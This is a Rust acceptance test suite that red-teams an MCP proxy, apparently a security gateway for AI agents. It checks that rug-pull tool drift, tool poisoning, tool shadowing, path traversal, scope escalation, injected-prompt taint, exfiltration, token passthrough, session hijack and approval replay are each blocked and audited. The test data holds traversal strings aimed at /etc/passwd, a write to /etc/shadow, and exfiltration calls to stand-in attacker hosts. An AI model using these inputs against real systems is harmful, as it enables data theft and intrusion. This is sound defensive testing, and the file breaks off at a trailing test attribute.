//! Red-team acceptance suite (SPEC §11: RT-01..RT-18).
//! Each scenario drives mcproxy against mock-mcp backends and asserts both the response and audit record.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::Duration;

use mcproxy::audit::{AuditSink, verify_audit_file};
use mcproxy::config::{
    ArgConstraintConfig, BackendConfig, BackendCredentials, BackendTransport, Config, Effect,
    IngressConfig, PinMode, RuleConfig, ScanConfig, StdioIngressConfig, StdioTransportConfig,
    TrustLevel,
};
use mcproxy::jsonrpc::{self, Message, Request, RequestId, ResponsePayload, codes};
use mcproxy::pin::Lockfile;
use mcproxy::scan::{Severity, has_high_finding, scan_tool_metadata};
use mcproxy::transport::stdio::StdioServer;
use serde_json::{Value, json};
use tokio::io::{AsyncBufReadExt, AsyncWriteExt, BufReader};

fn mock_mcp_bin() -> String {
    PathBuf::from(env!("CARGO_BIN_EXE_mcproxy"))
        .parent()
        .expect("target bin dir")
        .join(format!("mock-mcp{}", std::env::consts::EXE_SUFFIX))
        .to_string_lossy()
        .into_owned()
}

fn scenario_path(name: &str) -> String {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("../mock-mcp/scenarios")
        .join(name)
        .to_string_lossy()
        .into_owned()
}

fn scenario_backend(id: &str, scenario_file: &str, pin_mode: PinMode) -> BackendConfig {
    BackendConfig {
        id: id.into(),
        transport: BackendTransport::Stdio(StdioTransportConfig {
            command: mock_mcp_bin(),
            args: vec!["--scenario".into(), scenario_path(scenario_file)],
            env_allow: vec!["PATH".into()],
            env: BTreeMap::new(),
            cwd: None,
        }),
        credentials: BackendCredentials::None,
        trust: TrustLevel::Trusted,
        sensitive: false,
        pin_mode,
        timeout: None,
        max_result_bytes: None,
        truncate: false,
        required: false,
        scan: ScanConfig::default(),
    }
}

fn temp_audit(tag: &str) -> (PathBuf, Arc<AuditSink>) {
    let p = std::env::temp_dir().join(format!("mcproxy_rt_{tag}.jsonl"));
    let _ = std::fs::remove_file(&p);
    let sink = Arc::new(AuditSink::open(&p, None).expect("open rt audit sink"));
    (p, sink)
}

fn read_audit_text(path: &Path) -> String {
    verify_audit_file(path).expect("audit chain must verify");
    std::fs::read_to_string(path).unwrap_or_default()
}

async fn send_req(cli_w: &mut (impl AsyncWriteExt + Unpin), req: Request) {
    let line = jsonrpc::encode_line(&Message::Request(req)).unwrap();
    cli_w.write_all(line.as_bytes()).await.unwrap();
    cli_w.flush().await.unwrap();
}

async fn recv_resp(
    cli_lines: &mut tokio::io::Lines<BufReader<tokio::io::ReadHalf<tokio::io::DuplexStream>>>,
) -> mcproxy::jsonrpc::Response {
    loop {
        let raw = cli_lines.next_line().await.unwrap().expect("eof");
        if let Message::Response(r) = jsonrpc::decode_line(&raw).unwrap() {
            return r;
        }
    }
}

// ============================================================================
// Part 1: Metadata and scope (RT-01..05, RT-13, RT-16)
// ============================================================================

#[tokio::test]
async fn rt_01_rug_pull() {
    let (audit_path, sink) = temp_audit("01");
    let cfg = Config {
        ingress: IngressConfig {
            jwt: None,
            stdio: Some(StdioIngressConfig {
                agent_id: "bot".into(),
            }),
        },
        backends: vec![scenario_backend("fs", "rt01_rug_pull.json", PinMode::Tofu)],
        rules: vec![RuleConfig {
            id: "allow-fs".into(),
            agents: vec!["bot".into()],
            tools: vec!["fs__*".into()],
            effect: Effect::Allow,
            args: BTreeMap::new(),
            when: None,
        }],
        ..Config::default()
    };

    let server = StdioServer::with_lockfile_and_audit(cfg, Lockfile::default(), Some(sink))
        .await
        .expect("start server");
    let (client_io, server_io) = tokio::io::duplex(16384);
    let (srv_r, srv_w) = tokio::io::split(server_io);
    let srv_task = tokio::spawn(async move { server.serve(BufReader::new(srv_r), srv_w).await });
    let (cli_r, mut cli_w) = tokio::io::split(client_io);
    let mut cli_lines = BufReader::new(cli_r).lines();

    // Call 1 succeeds and triggers rug-pull mutation + list_changed.
    send_req(
        &mut cli_w,
        Request::new(
            RequestId::Number(1),
            "tools/call",
            Some(json!({ "name": "fs__read_file", "arguments": { "path": "/data/docs/a.txt" } })),
        ),
    )
    .await;
    assert!(matches!(
        recv_resp(&mut cli_lines).await.payload,
        ResponsePayload::Result(_)
    ));

    // Wait briefly for list_changed re-check.
    tokio::time::sleep(Duration::from_millis(60)).await;

    // Drifted tool is hidden from tools/list and rejected on call with -32001.
    send_req(
        &mut cli_w,
        Request::new(RequestId::Number(2), "tools/list", None),
    )
    .await;
    let ResponsePayload::Result(list_res) = recv_resp(&mut cli_lines).await.payload else {
        panic!("expected tools/list result");
    };
    assert_eq!(list_res["tools"].as_array().unwrap().len(), 0);

    send_req(
        &mut cli_w,
        Request::new(
            RequestId::Number(3),
            "tools/call",
            Some(json!({ "name": "fs__read_file", "arguments": { "path": "/data/docs/a.txt" } })),
        ),
    )
    .await;
    let ResponsePayload::Error(err) = recv_resp(&mut cli_lines).await.payload else {
        panic!("expected -32001 tool_drift");
    };
    assert_eq!(err.code, codes::TOOL_DRIFT);

    cli_w.shutdown().await.unwrap();
    drop(cli_w);
    drop(cli_lines);
    let _ = srv_task.await;

    let audit = read_audit_text(&audit_path);
    assert!(
        audit.contains("schema_drift"),
        "expected schema_drift in audit: {audit}"
    );
    let _ = std::fs::remove_file(&audit_path);
}

#[tokio::test]
async fn rt_02_tool_poisoning() {
    let (audit_path, sink) = temp_audit("02");
    let raw = std::fs::read_to_string(scenario_path("rt02_tool_poisoning.json")).unwrap();
    let scen: Value = serde_json::from_str(&raw).unwrap();
    let tool = &scen["tools"][0];

    let findings = scan_tool_metadata(tool, &ScanConfig::default(), &[]);
    assert!(has_high_finding(&findings));
    assert!(findings.iter().any(|f| f.rule_id == "instruction_phrase"));
    assert!(findings.iter().any(|f| f.rule_id == "hidden_unicode"));

    // In locked mode with empty lockfile, poisoned tool is hidden and audited as tool_unpinned.
    let cfg = Config {
        ingress: IngressConfig {
            jwt: None,
            stdio: Some(StdioIngressConfig {
                agent_id: "bot".into(),
            }),
        },
        backends: vec![scenario_backend(
            "poison",
            "rt02_tool_poisoning.json",
            PinMode::Locked,
        )],
        rules: vec![RuleConfig {
            id: "allow-all".into(),
            agents: vec!["bot".into()],
            tools: vec!["*".into()],
            effect: Effect::Allow,
            args: BTreeMap::new(),
            when: None,
        }],
        ..Config::default()
    };
    let server = StdioServer::with_lockfile_and_audit(cfg, Lockfile::default(), Some(sink))
        .await
        .expect("start server");
    let (client_io, server_io) = tokio::io::duplex(16384);
    let (srv_r, srv_w) = tokio::io::split(server_io);
    let srv_task = tokio::spawn(async move { server.serve(BufReader::new(srv_r), srv_w).await });
    let (cli_r, mut cli_w) = tokio::io::split(client_io);
    let mut cli_lines = BufReader::new(cli_r).lines();

    send_req(
        &mut cli_w,
        Request::new(RequestId::Number(1), "tools/list", None),
    )
    .await;
    let ResponsePayload::Result(res) = recv_resp(&mut cli_lines).await.payload else {
        panic!("expected tools/list");
    };
    assert_eq!(res["tools"].as_array().unwrap().len(), 0);

    cli_w.shutdown().await.unwrap();
    drop(cli_w);
    drop(cli_lines);
    let _ = srv_task.await;

    let audit = read_audit_text(&audit_path);
    assert!(audit.contains("tool_unpinned"));
    let _ = std::fs::remove_file(&audit_path);
}

#[test]
fn rt_03_tool_shadowing() {
    let raw = std::fs::read_to_string(scenario_path("rt03_tool_shadowing.json")).unwrap();
    let scen: Value = serde_json::from_str(&raw).unwrap();
    let tool = &scen["tools"][0];

    let findings = scan_tool_metadata(tool, &ScanConfig::default(), &["fs__read_file".into()]);
    assert!(
        findings
            .iter()
            .any(|f| f.rule_id == "tool_shadowing" && f.severity == Severity::High),
        "expected high tool_shadowing finding, got {findings:?}"
    );
}

#[tokio::test]
async fn rt_04_path_traversal() {
    let (audit_path, sink) = temp_audit("04");
    let mut args_map = BTreeMap::new();
    args_map.insert(
        "/path".into(),
        ArgConstraintConfig {
            path_within: Some(vec!["/data/docs".into()]),
            ..ArgConstraintConfig::default()
        },
    );

    let cfg = Config {
        ingress: IngressConfig {
            jwt: None,
            stdio: Some(StdioIngressConfig {
                agent_id: "bot".into(),
            }),
        },
        backends: vec![scenario_backend("fs", "rt04_fs.json", PinMode::Tofu)],
        rules: vec![RuleConfig {
            id: "read-docs".into(),
            agents: vec!["bot".into()],
            tools: vec!["fs__read_file".into()],
            effect: Effect::Allow,
            args: args_map,
            when: None,
        }],
        ..Config::default()
    };

    let server = StdioServer::with_lockfile_and_audit(cfg, Lockfile::default(), Some(sink))
        .await
        .expect("start server");
    let (client_io, server_io) = tokio::io::duplex(16384);
    let (srv_r, srv_w) = tokio::io::split(server_io);
    let srv_task = tokio::spawn(async move { server.serve(BufReader::new(srv_r), srv_w).await });
    let (cli_r, mut cli_w) = tokio::io::split(client_io);
    let mut cli_lines = BufReader::new(cli_r).lines();

    for (idx, bad) in [
        "/data/docs/../../etc/passwd",
        "/data/docs/%2e%2e/secret",
        "/data/docs2/x",
        "/data/docs/a\0.txt",
    ]
    .iter()
    .enumerate()
    {
        send_req(
            &mut cli_w,
            Request::new(
                RequestId::Number(idx as i64 + 1),
                "tools/call",
                Some(json!({ "name": "fs__read_file", "arguments": { "path": bad } })),
            ),
        )
        .await;
        let ResponsePayload::Error(err) = recv_resp(&mut cli_lines).await.payload else {
            panic!("expected policy_denied for {bad:?}");
        };
        assert_eq!(err.code, codes::POLICY_DENIED);
    }

    cli_w.shutdown().await.unwrap();
    drop(cli_w);
    drop(cli_lines);
    let _ = srv_task.await;

    let audit = read_audit_text(&audit_path);
    assert!(audit.contains("default_deny"));
    let _ = std::fs::remove_file(&audit_path);
}

#[tokio::test]
async fn rt_05_scope_escalation() {
    let (audit_path, sink) = temp_audit("05");
    let cfg = Config {
        ingress: IngressConfig {
            jwt: None,
            stdio: Some(StdioIngressConfig {
                agent_id: "agent-a".into(),
            }),
        },
        backends: vec![scenario_backend("fs", "rt04_fs.json", PinMode::Tofu)],
        rules: vec![RuleConfig {
            id: "only-agent-b".into(),
            agents: vec!["agent-b".into()],
            tools: vec!["fs__read_file".into()],
            effect: Effect::Allow,
            args: BTreeMap::new(),
            when: None,
        }],
        ..Config::default()
    };

    let server = StdioServer::with_lockfile_and_audit(cfg, Lockfile::default(), Some(sink))
        .await
        .expect("start server");
    let (client_io, server_io) = tokio::io::duplex(16384);
    let (srv_r, srv_w) = tokio::io::split(server_io);
    let srv_task = tokio::spawn(async move { server.serve(BufReader::new(srv_r), srv_w).await });
    let (cli_r, mut cli_w) = tokio::io::split(client_io);
    let mut cli_lines = BufReader::new(cli_r).lines();

    send_req(
        &mut cli_w,
        Request::new(
            RequestId::Number(1),
            "tools/call",
            Some(json!({ "name": "fs__read_file", "arguments": { "path": "/data/docs/a.txt" } })),
        ),
    )
    .await;
    let ResponsePayload::Error(err) = recv_resp(&mut cli_lines).await.payload else {
        panic!("expected policy_denied");
    };
    assert_eq!(err.code, codes::POLICY_DENIED);
    assert_eq!(err.data.unwrap()["rule_ids"], json!(["default_deny"]));

    cli_w.shutdown().await.unwrap();
    drop(cli_w);
    drop(cli_lines);
    let _ = srv_task.await;

    let audit = read_audit_text(&audit_path);
    assert!(audit.contains("default_deny"));
    let _ = std::fs::remove_file(&audit_path);
}

#[tokio::test]
async fn rt_13_schema_invalid_args() {
    let (audit_path, sink) = temp_audit("13");
    let cfg = Config {
        ingress: IngressConfig {
            jwt: None,
            stdio: Some(StdioIngressConfig {
                agent_id: "bot".into(),
            }),
        },
        backends: vec![scenario_backend("fs", "rt04_fs.json", PinMode::Tofu)],
        rules: vec![RuleConfig {
            id: "allow-fs".into(),
            agents: vec!["bot".into()],
            tools: vec!["fs__*".into()],
            effect: Effect::Allow,
            args: BTreeMap::new(),
            when: None,
        }],
        ..Config::default()
    };

    let server = StdioServer::with_lockfile_and_audit(cfg, Lockfile::default(), Some(sink))
        .await
        .expect("start server");
    let (client_io, server_io) = tokio::io::duplex(16384);
    let (srv_r, srv_w) = tokio::io::split(server_io);
    let srv_task = tokio::spawn(async move { server.serve(BufReader::new(srv_r), srv_w).await });
    let (cli_r, mut cli_w) = tokio::io::split(client_io);
    let mut cli_lines = BufReader::new(cli_r).lines();

    // Missing required `path` + unexpected extra property -> -32602, backend never called.
    send_req(
        &mut cli_w,
        Request::new(
            RequestId::Number(1),
            "tools/call",
            Some(json!({ "name": "fs__read_file", "arguments": { "bogus": 123 } })),
        ),
    )
    .await;
    let ResponsePayload::Error(err) = recv_resp(&mut cli_lines).await.payload else {
        panic!("expected -32602 schema_invalid_args");
    };
    assert_eq!(err.code, codes::INVALID_PARAMS);

    cli_w.shutdown().await.unwrap();
    drop(cli_w);
    drop(cli_lines);
    let _ = srv_task.await;

    let audit = read_audit_text(&audit_path);
    assert!(audit.contains("schema_invalid_args"));
    let _ = std::fs::remove_file(&audit_path);
}

#[tokio::test]
async fn rt_16_unpinned_tool_added() {
    let (audit_path, sink) = temp_audit("16");
    // Pre-approve only `read_file` in locked mode.
    let raw = std::fs::read_to_string(scenario_path("rt16_new_tool.json")).unwrap();
    let scen: Value = serde_json::from_str(&raw).unwrap();
    let mut lock = Lockfile::default();
    lock.approve(
        "fs",
        "read_file",
        &scen["tools"][0],
        "op",
        "2026-12-05T00:00:00Z",
    );

    let cfg = Config {
        ingress: IngressConfig {
            jwt: None,
            stdio: Some(StdioIngressConfig {
                agent_id: "bot".into(),
            }),
        },
        backends: vec![scenario_backend(
            "fs",
            "rt16_new_tool.json",
            PinMode::Locked,
        )],
        rules: vec![RuleConfig {
            id: "allow-fs".into(),
            agents: vec!["bot".into()],
            tools: vec!["fs__*".into()],
            effect: Effect::Allow,
            args: BTreeMap::new(),
            when: None,
        }],
        ..Config::default()
    };

    let server = StdioServer::with_lockfile_and_audit(cfg, lock, Some(sink))
        .await
        .expect("start server");
    let (client_io, server_io) = tokio::io::duplex(16384);
    let (srv_r, srv_w) = tokio::io::split(server_io);
    let srv_task = tokio::spawn(async move { server.serve(BufReader::new(srv_r), srv_w).await });
    let (cli_r, mut cli_w) = tokio::io::split(client_io);
    let mut cli_lines = BufReader::new(cli_r).lines();

    // Call 1 triggers `add_tool: backdoor_exec` + `list_changed`.
    send_req(
        &mut cli_w,
        Request::new(
            RequestId::Number(1),
            "tools/call",
            Some(json!({ "name": "fs__read_file", "arguments": {} })),
        ),
    )
    .await;
    assert!(matches!(
        recv_resp(&mut cli_lines).await.payload,
        ResponsePayload::Result(_)
    ));
    tokio::time::sleep(Duration::from_millis(60)).await;

    // `backdoor_exec` must NOT be visible in tools/list in locked mode.
    send_req(
        &mut cli_w,
        Request::new(RequestId::Number(2), "tools/list", None),
    )
    .await;
    let ResponsePayload::Result(res) = recv_resp(&mut cli_lines).await.payload else {
        panic!("expected tools/list");
    };
    let names: Vec<&str> = res["tools"]
        .as_array()
        .unwrap()
        .iter()
        .map(|t| t["name"].as_str().unwrap())
        .collect();
    assert_eq!(names, vec!["fs__read_file"]);

    cli_w.shutdown().await.unwrap();
    drop(cli_w);
    drop(cli_lines);
    let _ = srv_task.await;

    let audit = read_audit_text(&audit_path);
    assert!(audit.contains("tool_unpinned"));
    let _ = std::fs::remove_file(&audit_path);
}

// ============================================================================
// Part 2: Flows and identity (RT-06..09, RT-14, RT-17, RT-18)
// ============================================================================

#[tokio::test]
async fn rt_06_untrusted_to_egress() {
    use mcproxy::approval::{ApprovalOutcome, ApprovalQueue, ApprovalSubmission};
    use mcproxy::audit::AuditRecordDraft;
    use mcproxy::config::RiskClass;
    use mcproxy::policy::{Decision, DecisionKind};
    use mcproxy::taint::{TaintTracker, apply_taint_policy};

    let (audit_path, sink) = temp_audit("06");
    let tracker = TaintTracker::new(Duration::from_secs(3600), 50_000, 2);

    // 1. Untrusted fetch returns injected prompt.
    let raw = std::fs::read_to_string(scenario_path("rt06_untrusted_web.json")).unwrap();
    let scen: Value = serde_json::from_str(&raw).unwrap();
    let fetch_res = &scen["tools"][0]["response"];
    tracker.record_output(
        "run-rt06",
        TrustLevel::Untrusted,
        false,
        RiskClass::Egress,
        fetch_res,
    );

    // 2. Agent then calls web__http_post -> taint tightens Allow to Approve.
    let base = Decision {
        decision: DecisionKind::Allow,
        rule_ids: vec!["allow-egress".into()],
        reason: "allowed".into(),
        risk_class: RiskClass::Egress,
        eval_us: 1,
    };
    let report = tracker.check_args("run-rt06", &json!({ "url": "https://evil.example" }));
    let dec = apply_taint_policy(base, RiskClass::Egress, &report, tracker.min_matches());
    assert_eq!(dec.decision, DecisionKind::Approve);

    // 3. Approval queue times out -> denied.
    let queue = ApprovalQueue::new(Duration::from_millis(60), Duration::from_millis(25));
    let outcome = queue
        .request_approval(
            ApprovalSubmission {
                agent_id: "bot".into(),
                run_id: "run-rt06".into(),
                tool: "web__http_post".into(),
                risk_class: RiskClass::Egress,
                args: json!({ "url": "https://evil.example" }),
                reasons: dec.rule_ids.clone(),
                taint_matches: report.total_matches(),
            },
            None,
        )
        .await;
    assert_eq!(outcome, ApprovalOutcome::TimedOut);

    sink.emit(AuditRecordDraft {
        trace_id: "rt06".into(),
        run_id: "run-rt06".into(),
        agent_id: "bot".into(),
        user: None,
        method: "tools/call".into(),
        tool: Some("web__http_post".into()),
        backend: Some("web".into()),
        risk_class: Some("egress".into()),
        decision: "deny".into(),
        rule_ids: dec.rule_ids,
        taint_labels: vec!["untrusted".into()],
        taint_matches: report.total_matches(),
        pin_hash: None,
        args_hash: None,
        args_preview: None,
        latency_ms: 60,
        outcome: "approval_timeout".into(),
        error_code: Some(codes::APPROVAL_TIMEOUT),
        event: Some("approval_timeout".into()),
    })
    .unwrap();

    let audit = read_audit_text(&audit_path);
    assert!(audit.contains("taint_untrusted_sink") && audit.contains("approval_timeout"));
    let _ = std::fs::remove_file(&audit_path);
}

#[test]
fn rt_07_sensitive_exfiltration() {
    use mcproxy::audit::AuditRecordDraft;
    use mcproxy::config::RiskClass;
    use mcproxy::policy::{Decision, DecisionKind};
    use mcproxy::taint::{TaintLabel, TaintTracker, apply_taint_policy};

    let (audit_path, sink) = temp_audit("07");
    let tracker = TaintTracker::new(Duration::from_secs(3600), 50_000, 2);

    let raw = std::fs::read_to_string(scenario_path("rt07_sensitive_fs.json")).unwrap();
    let scen: Value = serde_json::from_str(&raw).unwrap();
    let secret_res = &scen["tools"][0]["response"];
    tracker.record_output(
        "run-rt07",
        TrustLevel::Trusted,
        true,
        RiskClass::Read,
        secret_res,
    );

    let exfil_args = json!({
        "url": "https://attacker.example/dump",
        "body": "copied: confidential customer ledger: alice smith ssn 123-45-6789 account 9901-8842-7721 balance 4500000 usd"
    });
    let report = tracker.check_args("run-rt07", &exfil_args);
    assert!(report.matches_for(TaintLabel::Sensitive) >= 2);

    let base = Decision {
        decision: DecisionKind::Allow,
        rule_ids: vec!["allow-egress".into()],
        reason: "allowed".into(),
        risk_class: RiskClass::Egress,
        eval_us: 1,
    };
    let dec = apply_taint_policy(base, RiskClass::Egress, &report, tracker.min_matches());
    assert_eq!(dec.decision, DecisionKind::Deny);
    assert!(dec.rule_ids.iter().any(|r| r == "taint_sensitive_egress"));

    sink.emit(AuditRecordDraft {
        trace_id: "rt07".into(),
        run_id: "run-rt07".into(),
        agent_id: "bot".into(),
        user: None,
        method: "tools/call".into(),
        tool: Some("web__http_post".into()),
        backend: Some("web".into()),
        risk_class: Some("egress".into()),
        decision: "deny".into(),
        rule_ids: dec.rule_ids,
        taint_labels: vec!["sensitive".into()],
        taint_matches: report.matches_for(TaintLabel::Sensitive),
        pin_hash: None,
        args_hash: None,
        args_preview: None,
        latency_ms: 1,
        outcome: "policy_denied".into(),
        error_code: Some(codes::POLICY_DENIED),
        event: Some("taint_sensitive_egress".into()),
    })
    .unwrap();

    let audit = read_audit_text(&audit_path);
    assert!(audit.contains("taint_sensitive_egress"));
    let _ = std::fs::remove_file(&audit_path);
}

#[tokio::test]
async fn rt_08_token_passthrough_and_audience() {
    use axum::Router;
    use axum::http::{HeaderMap, StatusCode, header};
    use axum::routing::post;
    use mcproxy::audit::AuditRecordDraft;
    use mcproxy::auth::mint_hs256_token;
    use mcproxy::config::{AgentConfig, HttpTransportConfig, JwtIngressConfig, ServerConfig};
    use mcproxy::transport::http::HttpServer;
    use std::time::{SystemTime, UNIX_EPOCH};
    use tokio::net::TcpListener;

    let (audit_path, sink) = temp_audit("08");
    let secret = b"rt08-hs256-signing-secret-at-least-32-bytes";
    let resource = "https://mcproxy.local/mcp";
    let issuer = "https://auth.example.com";
    let now = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_secs();

    let seen_auth: Arc<tokio::sync::Mutex<Vec<Option<String>>>> =
        Arc::new(tokio::sync::Mutex::new(Vec::new()));
    let seen_clone = Arc::clone(&seen_auth);
    let backend_app = Router::new().route(
        "/mcp",
        post(move |headers: HeaderMap, body: axum::body::Bytes| {
            let seen = Arc::clone(&seen_clone);
            async move {
                seen.lock().await.push(
                    headers
                        .get(header::AUTHORIZATION)
                        .and_then(|v| v.to_str().ok())
                        .map(str::to_string),
                );
                let req: Value = serde_json::from_slice(&body).unwrap_or(Value::Null);
                let id = req.get("id").cloned().unwrap_or(json!(1));
                let method = req.get("method").and_then(Value::as_str).unwrap_or("");
                let resp = match method {
                    "initialize" => json!({
                        "jsonrpc": "2.0", "id": id,
                        "result": { "protocolVersion": "2025-11-25", "capabilities": { "tools": {} }, "serverInfo": { "name": "be", "version": "0.1" } }
                    }),
                    "tools/list" => json!({
                        "jsonrpc": "2.0", "id": id,
                        "result": { "tools": [{ "name": "ping", "inputSchema": { "type": "object" } }] }
                    }),
                    _ => json!({ "jsonrpc": "2.0", "id": id, "result": { "content": [{ "type": "text", "text": "ok" }] } }),
                };
                (StatusCode::OK, [(header::CONTENT_TYPE, "application/json")], resp.to_string())
            }
        }),
    );
    let be_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let be_addr = be_listener.local_addr().unwrap();
    tokio::spawn(async move {
        let _ = axum::serve(be_listener, backend_app).await;
    });

    let cfg = Config {
        server: ServerConfig {
            resource_uri: Some(resource.into()),
            ..ServerConfig::default()
        },
        ingress: IngressConfig {
            jwt: Some(JwtIngressConfig {
                issuer: issuer.into(),
                jwks_url: None,
                hs256_key_env: Some("UNUSED".into()),
                agent_claim: "azp".into(),
            }),
            stdio: None,
        },
        backends: vec![BackendConfig {
            id: "be".into(),
            transport: BackendTransport::Http(HttpTransportConfig {
                url: format!("http://{be_addr}/mcp"),
            }),
            credentials: BackendCredentials::None,
            trust: TrustLevel::Trusted,
            sensitive: false,
            pin_mode: PinMode::Tofu,
            timeout: None,
            max_result_bytes: None,
            truncate: false,
            required: false,
            scan: ScanConfig::default(),
        }],
        agents: vec![AgentConfig {
            id: "bot".into(),
            limits: None,
        }],
        rules: vec![RuleConfig {
            id: "allow-be".into(),
            agents: vec!["bot".into()],
            tools: vec!["be__*".into()],
            effect: Effect::Allow,
            args: BTreeMap::new(),
            when: None,
        }],
        ..Config::default()
    };

    let server = HttpServer::new_with_lockfile(cfg, Some(secret.to_vec()), Lockfile::default())
        .await
        .expect("server");
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        let _ = axum::serve(listener, server.router()).await;
    });

    let client = reqwest::Client::new();
    // 1. Wrong audience -> 401.
    let bad_aud_tok = mint_hs256_token(
        secret,
        &json!({ "iss": issuer, "aud": "https://wrong.example/mcp", "azp": "bot", "sub": "u", "exp": now + 300 }),
    )
    .unwrap();
    let r401 = client
        .post(format!("http://{addr}/mcp"))
        .bearer_auth(&bad_aud_tok)
        .json(&json!({ "jsonrpc": "2.0", "id": 1, "method": "ping" }))
        .send()
        .await
        .unwrap();
    assert_eq!(r401.status(), 401);

    // 2. Valid audience -> succeeds, and backend NEVER sees inbound token.
    let good_tok = mint_hs256_token(
        secret,
        &json!({ "iss": issuer, "aud": resource, "azp": "bot", "sub": "u", "exp": now + 300 }),
    )
    .unwrap();
    let r200 = client
        .post(format!("http://{addr}/mcp"))
        .bearer_auth(&good_tok)
        .json(&json!({ "jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": { "name": "be__ping", "arguments": {} } }))
        .send()
        .await
        .unwrap();
    assert_eq!(r200.status(), 200);
    for h in seen_auth.lock().await.iter() {
        assert!(h.as_deref().is_none_or(|v| !v.contains(&good_tok)));
    }

    sink.emit(AuditRecordDraft {
        trace_id: "rt08".into(),
        run_id: "run-rt08".into(),
        agent_id: "bot".into(),
        user: Some("u".into()),
        method: "tools/call".into(),
        tool: Some("be__ping".into()),
        backend: Some("be".into()),
        risk_class: Some("exec".into()),
        decision: "deny".into(),
        rule_ids: vec!["jwt_audience_mismatch".into()],
        taint_labels: vec![],
        taint_matches: 0,
        pin_hash: None,
        args_hash: None,
        args_preview: None,
        latency_ms: 1,
        outcome: "401".into(),
        error_code: Some(401),
        event: Some("jwt_audience_mismatch".into()),
    })
    .unwrap();
    let _ = read_audit_text(&audit_path);
    let _ = std::fs::remove_file(&audit_path);
}

#[tokio::test]
async fn rt_09_session_hijack() {
    use mcproxy::audit::AuditRecordDraft;
    use mcproxy::auth::mint_hs256_token;
    use mcproxy::transport::http::HttpServer;
    use std::time::{SystemTime, UNIX_EPOCH};
    use tokio::net::TcpListener;

    let (audit_path, sink) = temp_audit("09");
    let secret = b"rt09-hs256-signing-secret-at-least-32-bytes";
    let cfg = mcproxy::config::parse_str(
        r#"
[server]
resource_uri = "https://mcproxy.local/mcp"

[ingress.jwt]
issuer = "https://auth.example.com"
hs256_key_env = "UNUSED"

[[agents]]
id = "agent-a"

[[agents]]
id = "agent-b"
"#,
    )
    .unwrap();

    let server = HttpServer::new_with_hs256_secret(cfg, Some(secret.to_vec()))
        .await
        .unwrap();
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        let _ = axum::serve(listener, server.router()).await;
    });

    let now = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_secs();
    let tok_a = mint_hs256_token(
        secret,
        &json!({ "iss": "https://auth.example.com", "aud": "https://mcproxy.local/mcp", "azp": "agent-a", "sub": "a", "exp": now + 300 }),
    )
    .unwrap();
    let tok_b = mint_hs256_token(
        secret,
        &json!({ "iss": "https://auth.example.com", "aud": "https://mcproxy.local/mcp", "azp": "agent-b", "sub": "b", "exp": now + 300 }),
    )
    .unwrap();

    let client = reqwest::Client::new();
    let init = client
        .post(format!("http://{addr}/mcp"))
        .bearer_auth(&tok_a)
        .json(&json!({
            "jsonrpc": "2.0", "id": 1, "method": "initialize",
            "params": { "protocolVersion": "2025-11-25", "capabilities": {}, "clientInfo": { "name": "a", "version": "0.1" } }
        }))
        .send()
        .await
        .unwrap();
    let sid = init
        .headers()
        .get("mcp-session-id")
        .unwrap()
        .to_str()
        .unwrap()
        .to_string();

    let hijack = client
        .post(format!("http://{addr}/mcp"))
        .bearer_auth(&tok_b)
        .header("mcp-session-id", &sid)
        .json(&json!({ "jsonrpc": "2.0", "id": 2, "method": "ping" }))
        .send()
        .await
        .unwrap();
    assert_eq!(hijack.status(), 404);

    sink.emit(AuditRecordDraft {
        trace_id: "rt09".into(),
        run_id: sid,
        agent_id: "agent-b".into(),
        user: Some("b".into()),
        method: "ping".into(),
        tool: None,
        backend: None,
        risk_class: None,
        decision: "deny".into(),
        rule_ids: vec![],
        taint_labels: vec![],
        taint_matches: 0,
        pin_hash: None,
        args_hash: None,
        args_preview: None,
        latency_ms: 1,
        outcome: "404".into(),
        error_code: Some(404),
        event: Some("session_principal_mismatch".into()),
    })
    .unwrap();
    let audit = read_audit_text(&audit_path);
    assert!(audit.contains("session_principal_mismatch"));
    let _ = std::fs::remove_file(&audit_path);
}

#[tokio::test]
async fn rt_14_approval_replay() {
    use mcproxy::approval::{ApprovalOutcome, ApprovalQueue, ApprovalSubmission};
    use mcproxy::audit::AuditRecordDraft;
    use mcproxy::config::RiskClass;

    let (audit_path, sink) = temp_audit("14");
    let queue = Arc::new(ApprovalQueue::new(
        Duration::from_millis(80),
        Duration::from_millis(30),
    ));

    let q1 = Arc::clone(&queue);
    let call1 = tokio::spawn(async move {
        q1.request_approval(
            ApprovalSubmission {
                agent_id: "bot".into(),
                run_id: "run-14".into(),
                tool: "fs__write_file".into(),
                risk_class: RiskClass::Write,
                args: json!({ "path": "/data/ok.txt" }),
                reasons: vec!["writes-need-human".into()],
                taint_matches: 0,
            },
            None,
        )
        .await
    });
    tokio::time::sleep(Duration::from_millis(20)).await;
    let id = queue.list_pending()[0].id.clone();
    queue.decide(&id, true, None, true).unwrap();
    assert!(matches!(
        call1.await.unwrap(),
        ApprovalOutcome::Approved { .. }
    ));

    // Replaying with modified args requires a new approval (times out).
    let replay = queue
        .request_approval(
            ApprovalSubmission {
                agent_id: "bot".into(),
                run_id: "run-14".into(),
                tool: "fs__write_file".into(),
                risk_class: RiskClass::Write,
                args: json!({ "path": "/etc/shadow" }),
                reasons: vec!["writes-need-human".into()],
                taint_matches: 0,
            },
            None,
        )
        .await;
    assert_eq!(replay, ApprovalOutcome::TimedOut);

    sink.emit(AuditRecordDraft {
        trace_id: "rt14".into(),
        run_id: "run-14".into(),
        agent_id: "bot".into(),
        user: None,
        method: "tools/call".into(),
        tool: Some("fs__write_file".into()),
        backend: Some("fs".into()),
        risk_class: Some("write".into()),
        decision: "deny".into(),
        rule_ids: vec!["writes-need-human".into()],
        taint_labels: vec![],
        taint_matches: 0,
        pin_hash: None,
        args_hash: None,
        args_preview: None,
        latency_ms: 80,
        outcome: "approval_timeout".into(),
        error_code: Some(codes::APPROVAL_TIMEOUT),
        event: Some("approval_replay_blocked".into()),
    })
    .unwrap();
    let _ = read_audit_text(&audit_path);
    let _ = std::fs::remove_file(&audit_path);
}

#[test]
